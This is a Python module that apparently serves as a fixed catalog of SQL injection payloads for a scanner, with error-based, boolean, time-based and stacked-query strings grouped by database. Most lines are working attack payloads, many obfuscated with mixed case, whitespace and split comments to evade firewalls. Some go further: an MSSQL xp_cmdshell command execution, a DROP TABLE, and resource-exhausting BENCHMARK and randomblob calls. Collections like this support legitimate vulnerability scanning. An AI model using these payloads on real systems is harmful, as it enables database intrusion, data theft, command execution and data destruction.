"""Axiom-owned SQLi payload catalog (deterministic snapshot of
Aimy tools.payload_engine at waf_name=None, random.seed=20261007).
Core detection logic is preserved; payload generation is the peripheral
input source that was contracted-adapted from live Aimy engine to an
Axiom-owned deterministic catalog."""

from typing import Dict, List, Tuple


ERR_NUMERIC = [
    '%27\tOr\t1%3d1--\t',
    '%27\nOr\n1%3d1--\n',
    '%27\rOr\r1%3d1--\r',
    '1%27\toR\t%271%27%3d%271',
    '1%27\noR\n%271%27%3d%271',
    '1%27\roR\r%271%27%3d%271',
    '1%27\tOr\t1%3d1--\t',
    '1%27\nOr\n1%3d1--\n',
    '1%27\rOr\r1%3d1--\r',
    '1%22\toR\t%221%22%3d%221',
    '1%22\noR\n%221%22%3d%221',
    '1%22\roR\r%221%22%3d%221',
    '1\t/**/AND/**/\t1%3d1',
    '1\n/**/AND/**/\n1%3d1',
    '1\r/**/AND/**/\r1%3d1',
    '1\taNd\t1%3d2',
    '1\naNd\n1%3d2',
    '1\raNd\r1%3d2',
    '1;\tSeLEcT\t1',
    '1;\nSeLEcT\n1',
    '1;\rSeLEcT\r1',
    '1%27\tORDEr\tBy\t100--\t',
    '1%27\nORDEr\nBy\n100--\n',
    '1%27\rORDEr\rBy\r100--\r',
    '1%27\tGRoUp\tBY\t1,2,3,4--\t',
    '1%27\nGRoUp\nBY\n1,2,3,4--\n',
    '1%27\rGRoUp\rBY\r1,2,3,4--\r',
    '1%27\thAViNG\t1%3d1--\t',
    '1%27\nhAViNG\n1%3d1--\n',
    '1%27\rhAViNG\r1%3d1--\r',
    '1%27\tANd\t1%3d1\tuNIOn\tSElECT\t1,2,3\tIntO\t@a,@b,@c--\t',
    '1%27\nANd\n1%3d1\nuNIOn\nSElECT\n1,2,3\nIntO\n@a,@b,@c--\n',
    '1%27\rANd\r1%3d1\ruNIOn\rSElECT\r1,2,3\rIntO\r@a,@b,@c--\r',
    '1%27\tANd\t1%3dUTL_INADDR.GET_HOST_NAME(%271.1.1.1%27)--\t',
    '1%27\nANd\n1%3dUTL_INADDR.GET_HOST_NAME(%271.1.1.1%27)--\n',
    '1%27\rANd\r1%3dUTL_INADDR.GET_HOST_NAME(%271.1.1.1%27)--\r',
    '1%27\tand\t1%3dCONVERT(int,(SEL/**/ECT\tDB_NAME()))--\t',
    '1%27\nand\n1%3dCONVERT(int,(SEL/**/ECT\nDB_NAME()))--\n',
    '1%27\rand\r1%3dCONVERT(int,(SEL/**/ECT\rDB_NAME()))--\r',
    '1%27\tANd\t1%3dCAST((SEL/**/ECT\tversion())\taS\tint)--\t',
    '1%27\nANd\n1%3dCAST((SEL/**/ECT\nversion())\naS\nint)--\n',
    '1%27\rANd\r1%3dCAST((SEL/**/ECT\rversion())\raS\rint)--\r',
    '1%bf%27',
    '1%27\toR\t1%3d1\taNd\t1%3d1--\t',
    '1%27\noR\n1%3d1\naNd\n1%3d1--\n',
    '1%27\roR\r1%3d1\raNd\r1%3d1--\r',
    '1%27\tANd\t%27a%27%3d%27a%27--\t',
    '1%27\nANd\n%27a%27%3d%27a%27--\n',
    '1%27\rANd\r%27a%27%3d%27a%27--\r',
    '1%27\t/**/OR/**/\tRAND()%3dRAND()--\t',
]


ERR_STRING = [
    '%27',
    '%22',
    '%27)',
    '%27))',
    '\\%27',
    '`',
    '%27\tOr\t%271%27%3d%271',
    '%27\nOr\n%271%27%3d%271',
    '%27\rOr\r%271%27%3d%271',
    '%27\tOr\t1%3d1--\t',
    '%27\nOr\n1%3d1--\n',
    '%27\rOr\r1%3d1--\r',
    '%27\tor\t1%3d1#',
    '%27\nor\n1%3d1#',
    '%27\ror\r1%3d1#',
    '%27\toR\t1%3d1/*',
    '%27\noR\n1%3d1/*',
    '%27\roR\r1%3d1/*',
    '%27;\tSELeCT\t1--\t',
    '%27;\nSELeCT\n1--\n',
    '%27;\rSELeCT\r1--\r',
    '%27\tunioN\tSeLEcT\t1--\t',
    '%27\nunioN\nSeLEcT\n1--\n',
    '%27\runioN\rSeLEcT\r1--\r',
    '%27\tuNion\tsElECt\t1,2--\t',
    '%27\nuNion\nsElECt\n1,2--\n',
    '%27\ruNion\rsElECt\r1,2--\r',
    '%27\tUNiON\tselEct\t1,2,3--\t',
    '%27\nUNiON\nselEct\n1,2,3--\n',
    '%27\rUNiON\rselEct\r1,2,3--\r',
    '%22\toR\t%221%22%3d%221',
    '%22\noR\n%221%22%3d%221',
    '%22\roR\r%221%22%3d%221',
    '%22\toR\t1%3d1--\t',
    '%22\noR\n1%3d1--\n',
    '%22\roR\r1%3d1--\r',
    '%27\taNd\t%271%27%3d%271',
    '%27\naNd\n%271%27%3d%271',
    '%27\raNd\r%271%27%3d%271',
    '%27\tor\t1%3d1--\t-',
    '%27\nor\n1%3d1--\n-',
    '%27\ror\r1%3d1--\r-',
    '%27\tOr\t1%3d1\tLIMIT\t1--\t',
    '%27\nOr\n1%3d1\nLIMIT\n1--\n',
    '%27\rOr\r1%3d1\rLIMIT\r1--\r',
    '%27\t/**/OR/**/\t%271%27%3d%271%27--\t',
    '%27\n/**/OR/**/\n%271%27%3d%271%27--\n',
    '%27\r/**/OR/**/\r%271%27%3d%271%27--\r',
    '%27\tOr\t1%3d1\taNd\tEXT/**/RACTVALUE(1,CONCAT(0x7e,version()))--\t',
    '%27\nOr\n1%3d1\naNd\nEXT/**/RACTVALUE(1,CONCAT(0x7e,version()))--\n',
]


BOOL_NUMERIC = [
    [
        '1 and 1=1',
        '1 aNd 1=2',
    ],
    [
        '1 aND 1=1-- ',
        '1 AnD 1=2-- ',
    ],
    [
        "1' AND '1'='1",
        "1' aND '1'='2",
    ],
    [
        "1' or '1'='1' -- ",
        "1' OR '1'='2' -- ",
    ],
    [
        '1||1',
        '1||2',
    ],
    [
        '1 ANd 1=1 ANd 1=1-- ',
        '1 AND 1=2 AnD 1=1-- ',
    ],
    [
        "1 aNd typeof(1)='integer'-- ",
        "1 anD typeof(1)='text'-- ",
    ],
    [
        '1 AND 1=1 aND ROWNUM=1-- ',
        '1 And 1=2 ANd ROWNUM=1-- ',
    ],
    [
        '1 aNd 1=1 ANd 1 IN (selEct 1)-- ',
        '1 AND 1=2 aNd 1 IN (sELect 1)-- ',
    ],
    [
        '1 And (Select CASE WHEN 1=1 THEN 1 ELSE 1/0 END)>0-- ',
        '1 anD (sELeCT CASE WHEN 1=2 THEN 1 ELSE 1/0 END)>0-- ',
    ],
    [
        '1 anD (selECt 1)=1-- ',
        '1 AnD (seleCT 1)=2-- ',
    ],
    [
        "1' ANd '1'='1'-- ",
        "1' AND '1'='2'-- ",
    ],
    [
        '1 And 1=1 aNd 1=1-- ',
        '1 aND 1=1 aND 1=2-- ',
    ],
]


BOOL_STRING = [
    [
        "' AND '1'='1",
        "' anD '1'='2",
    ],
    [
        "' AnD 1=1-- ",
        "' ANd 1=2-- ",
    ],
    [
        '" and "1"="1',
        '" AnD "1"="2',
    ],
    [
        '") aND 1=1-- ',
        '") aNd 1=2-- ',
    ],
    [
        "' Or NoT 1=0-- ",
        "' OR Not 1=1-- ",
    ],
    [
        "' or '1'='1' -- ",
        "' oR '1'='2' -- ",
    ],
    [
        "'||'1'='1",
        "'||'1'='2",
    ],
    [
        "' AND 1=1#",
        "' AnD 1=2#",
    ],
    [
        "' AND 1=1/*",
        "' and 1=2/*",
    ],
    [
        "' ANd 1=1 aNd SUBSTR((SELECT DATABASE()),1,1)>'a'-- ",
        "' And 1=2 aND SUBSTR((SELECT DATABASE()),1,1)>'a'-- ",
    ],
    [
        "' AND 1=1 anD typeof(1)='integer'-- ",
        "' aNd 1=2 And typeof(1)='integer'-- ",
    ],
    [
        "' aND 1=1 and ROWNUM=1-- ",
        "' aNd 1=2 and ROWNUM=1-- ",
    ],
    [
        "' AND 1=1 AND RAND()<1-- ",
        "' AnD 1=2 And RAND()<1-- ",
    ],
    [
        "' aNd (SeleCt CASE WHEN 1=1 THEN 1 ELSE 1/0 END)>0-- ",
        "' AND (seLecT CASE WHEN 1=2 THEN 1 ELSE 1/0 END)>0-- ",
    ],
    [
        "' And (SELECT 1)=1-- ",
        "' AnD (seLEcT 1)=2-- ",
    ],
    [
        "' and (SElecT COUNT(*) fRom information_schema.tables)>0-- ",
        "' AND (sELeCt COUNT(*) FroM information_schema.tables)<0-- ",
    ],
    [
        "' And 1=1 and (sELeCT 1)=1-- ",
        "' aND 1=1 anD (SeLecT 1)=2-- ",
    ],
]


TIME_PAYLOADS = [
    "' OR SLEEP(3)-- ",
    "' OR SLEEP(2)-- ",
    "' AND SLEEP(3)-- ",
    "1' AND SLEEP(3)-- ",
    "' or 1=1 and SLEEP(3)-- ",
    "') OR SLEEP(3)-- ",
    "') aNd SLEEP(3)-- ",
    "1' or SLEEP(3)-- ",
    "' or 1=1 or SLEEP(3)-- ",
    "' uNIoN seLEcT SLEEP(3)-- ",
    '1 anD SLEEP(3)-- ',
    "' anD SLEEP(3)#",
    "' And SLEEP(3)/*",
    "1' AND (sElECt SLEEP(3))-- ",
    "' or BENCHMARK(3000000,MD5(1))-- ",
    "' AND BENCHMARK(5000000,MD5('a'))-- ",
    "' aNd (seLEcT COUNT(*) FrOM (seLEct SLEEP(3))a)-- ",
    "1' aNd SLEEP(3) ANd '1'='1",
    "' And BENCHMARK(10000000,SHA1('x'))-- ",
    "' aNd SLEEP(3) anD 'a'='a",
    "1' anD SLEEP(3) AND '1'='1",
    '1 anD SLEEP(3)-- ',
    "' Or 1=1 and SLEEP(3)#",
    "' WAITFor delAy '0:0:3'-- ",
    "'; WAItFor DelAy '0:0:2'-- ",
    "' Or 1=1; WaiTfor DElAY '0:0:2'-- ",
    "1'; wAITfoR dElay '0:0:3'-- ",
    '" wAitFOR deLAY \'0:0:3\'-- ',
    "1; waiTfOr DeLAy '0:0:3'-- ",
    "'; wAitFOR delaY '0:0:3'-- -",
    "1'; IF 1=1 waItfOR DeLAY '0:0:3'-- ",
    "'; iF (1=1) WAItFOR dElaY '0:0:3'-- ",
    "1'; waITfOr DelAY '0:0:3'-- ",
    "1'; wAitfor deLAy '0:0:3'-- ",
    "'; iF (1=1) WAiTFor deLaY '0:0:3'-- ",
    "' Or pg_sleep(3)-- ",
    "') OR pg_sleep(3)-- ",
    "'; SElECt pg_sleep(3)-- ",
    "1' Or pg_sleep(3)-- ",
    "' OR 1=1; SeleCt pg_sleep(3)-- ",
    '1; SeLect pg_sleep(3)-- ',
    "'; SElEct pg_sleep(3);-- ",
    "'; sELECt CASE WHEN 1=1 THEN pg_sleep(3) END-- ",
    "'; SELecT pg_sleep(3)-- ",
    "1' aND pg_sleep(3)-- ",
    "1'; sELeCt pg_sleep(3)-- ",
    "'; SeLEcT pg_sleep(3);-- ",
    "' or 1=1 And DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
    "1' AnD DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
    "' AND 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
    "'; DBMS_LOCK.SLEEP(3)-- ",
    '1; DBMS_LOCK.SLEEP(3)-- ',
    "' and 1=1 aNd DBMS_LOCK.SLEEP(3)-- ",
    "' aND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
    "1' ANd DBMS_LOCK.SLEEP(3)-- ",
    "1' AnD DBMS_PIPE.RECEIVE_MESSAGE('x',3)-- ",
    "1' ANd 1=DBMS_PIPE.RECEIVE_MESSAGE('x',3)-- ",
    "' AnD 1=1 AND randomblob(500000000)-- ",
    "1' ANd randomblob(500000000)-- ",
    "' ANd 1=1 ANd (Select count(*) froM (sEleCt 1 uNiON sELecT 2 UniOn sELECT 3))-- ",
    '1 AnD randomblob(500000000)-- ',
    "' anD 1=1 And randomblob(1000000000)-- ",
    "' AnD 1=1 anD (sElecT count(*) fRoM pragma_table_info('x'))-- ",
    "' or 1=1 oR SLEEP(3)-- ",
    "adMiN' oR SLEEP(3)-- ",
    "1' oR '1'='1' OR SLEEP(3)-- ",
    "' OR '1'='1' aND SLEEP(3)-- ",
    "'; SelECT pg_sleep(3)-- ",
    "' WAItFOR dElay '0:0:3'-- ",
]


STACKED_NUMERIC = [
    '1; SelECt 1-- ',
    "1'; sElect 1-- ",
    '1; SElEct SLEEP(0)-- ',
]


STACKED_STRING = [
    "'; seLECt 1-- ",
    "'; SELECt 1;-- ",
    '"; sElEct 1-- ',
    "'; DRop TABle if existS x-- ",
    "'; selECT SLEEP(0)-- ",
    "'; sElEcT pg_sleep(0)-- ",
    "'; waItFoR Delay '0:0:0'-- ",
]


DBMS_FAMILIES = [
    'MySQL',
    'MSSQL',
    'PostgreSQL',
    'Oracle',
    'SQLite',
]




DBMS_HINTS = [
    'mysql',
    'mssql',
    'postgresql',
    'oracle',
]




FOR_DBMS: Dict[str, List[str]] = {
    'MySQL': [
        "' aND (SelecT 1 FroM (SeLeCt COUNT(*),CONCAT((SELECT DATABASE()),FLOOR(RAND(0)*2))x from information_schema.tables GrOUP By x)a)-- ",
        "' AnD (SelECt * fROm (seLECT 1)j JOIN (seLECt 2)k)-- ",
        "1' anD 1=1 uNion SeLecT 1,2,3 iNtO @a,@b,@c-- ",
        "'",
        '"',
        "')",
    ],
    'MSSQL': [
        "'; EXec master..xp_cmdshell 'whoami'-- ",
        "' aNd 1=(SELECT 1/0)-- ",
        "1' AnD 1=CONVERT(int,(SELECT DB_NAME()))-- ",
        "'",
        '"',
        "')",
    ],
    'PostgreSQL': [
        "' AND 1=CAST((SELECT current_database()) As int)-- ",
        "1' ANd 1=CAST((SELECT version()) AS int)-- ",
        "'; sElECt 1/0-- ",
        "'",
        '"',
        "')",
    ],
    'Oracle': [
        "' aNd 1=TO_NUMBER((SELECT banner FrOM v$version wHere rownum=1))-- ",
        "1' ANd 1=UTL_INADDR.GET_HOST_NAME('1.1.1.1')-- ",
        "'",
        '"',
        "')",
        "'))",
    ],
    'SQLite': [
        "' ANd 1=1 aND load_extension('')-- ",
        "'",
        '"',
        "')",
        "'))",
        "\\'",
    ],
}


TIME_FOR_DBMS: Dict[str, List[str]] = {
    'MySQL': [
        "' Or SLEEP(3)-- ",
        "' oR SLEEP(2)-- ",
        "' ANd SLEEP(3)-- ",
        "1' AnD SLEEP(3)-- ",
        "' OR 1=1 anD SLEEP(3)-- ",
        "') OR SLEEP(3)-- ",
        "') and SLEEP(3)-- ",
        "1' oR SLEEP(3)-- ",
        "' oR 1=1 or SLEEP(3)-- ",
        "' unIon select SLEEP(3)-- ",
        '1 And SLEEP(3)-- ',
        "' and SLEEP(3)#",
        "' aND SLEEP(3)/*",
        "1' And (sElecT SLEEP(3))-- ",
        "' OR BENCHMARK(3000000,MD5(1))-- ",
        "' AND BENCHMARK(5000000,MD5('a'))-- ",
        "' And (SElecT COUNT(*) FRoM (SELect SLEEP(3))a)-- ",
        "1' AND SLEEP(3) AnD '1'='1",
        "' anD BENCHMARK(10000000,SHA1('x'))-- ",
        "' and SLEEP(3) and 'a'='a",
        "1' aNd SLEEP(3) aND '1'='1",
        '1 aND SLEEP(3)-- ',
        "' Or 1=1 and SLEEP(3)#",
    ],
    'MSSQL': [
        "' waITfOR DeLaY '0:0:3'-- ",
        "'; wAiTFOr DeLay '0:0:2'-- ",
        "' OR 1=1; WaItFoR DeLAy '0:0:2'-- ",
        "1'; waitfOr dELAY '0:0:3'-- ",
        '" wAitFOr dElaY \'0:0:3\'-- ',
        "1; wAitfOr DeLAy '0:0:3'-- ",
        "'; WAiTFor deLAy '0:0:3'-- -",
        "1'; If 1=1 waITFor delAy '0:0:3'-- ",
        "'; If (1=1) WAitfOR dELAy '0:0:3'-- ",
        "1'; WAITFor DelAy '0:0:3'-- ",
        "1'; waITFOr DELaY '0:0:3'-- ",
        "'; If (1=1) WaitFOR DeLAy '0:0:3'-- ",
    ],
    'PostgreSQL': [
        "' or pg_sleep(3)-- ",
        "') OR pg_sleep(3)-- ",
        "'; SELeCt pg_sleep(3)-- ",
        "1' or pg_sleep(3)-- ",
        "' or 1=1; SeLect pg_sleep(3)-- ",
        '1; SelECt pg_sleep(3)-- ',
        "'; seLeCT pg_sleep(3);-- ",
        "'; SELEct CASE WHEN 1=1 THEN pg_sleep(3) END-- ",
        "'; sELEcT pg_sleep(3)-- ",
        "1' and pg_sleep(3)-- ",
        "1'; SelecT pg_sleep(3)-- ",
        "'; seLect pg_sleep(3);-- ",
    ],
    'Oracle': [
        "' OR 1=1 AnD DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
        "1' anD DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
        "' anD 1=1 aND DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
        "'; DBMS_LOCK.SLEEP(3)-- ",
        '1; DBMS_LOCK.SLEEP(3)-- ',
        "' And 1=1 anD DBMS_LOCK.SLEEP(3)-- ",
        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- ",
        "1' anD DBMS_LOCK.SLEEP(3)-- ",
        "1' AnD DBMS_PIPE.RECEIVE_MESSAGE('x',3)-- ",
        "1' anD 1=DBMS_PIPE.RECEIVE_MESSAGE('x',3)-- ",
    ],
    'SQLite': [
        "' aND 1=1 ANd randomblob(500000000)-- ",
        "1' aNd randomblob(500000000)-- ",
        "' AnD 1=1 AND (sElEct count(*) fROm (sElECt 1 uNiON selEcT 2 UNioN SElEcT 3))-- ",
        '1 AnD randomblob(500000000)-- ',
        "' and 1=1 And randomblob(1000000000)-- ",
        "' and 1=1 aNd (SeLECt count(*) frOM pragma_table_info('x'))-- ",
    ],
}

def generate_sqli_error(context="string", waf_name=None):
    return list(ERR_STRING if context == "string" else ERR_NUMERIC)


def generate_sqli_boolean(context="string", waf_name=None):
    src = BOOL_STRING if context == "string" else BOOL_NUMERIC
    return [tuple(p) for p in src]


def generate_sqli_time(waf_name=None):
    return list(TIME_PAYLOADS)


def generate_sqli_stacked(context="string", waf_name=None):
    return list(STACKED_STRING if context == "string" else STACKED_NUMERIC)


def generate_for_dbms(seed_group, seed_key, dbms, context="all", waf_name=None, max_payloads=50):
    payloads = list(FOR_DBMS.get(dbms, []))
    if max_payloads and len(payloads) > max_payloads:
        payloads = payloads[:max_payloads]
    return [{"dbms": dbms, "payload": p} for p in payloads]


def generate_sqli_time_for(dbms, waf_name=None):
    return list(TIME_FOR_DBMS.get(dbms, []))
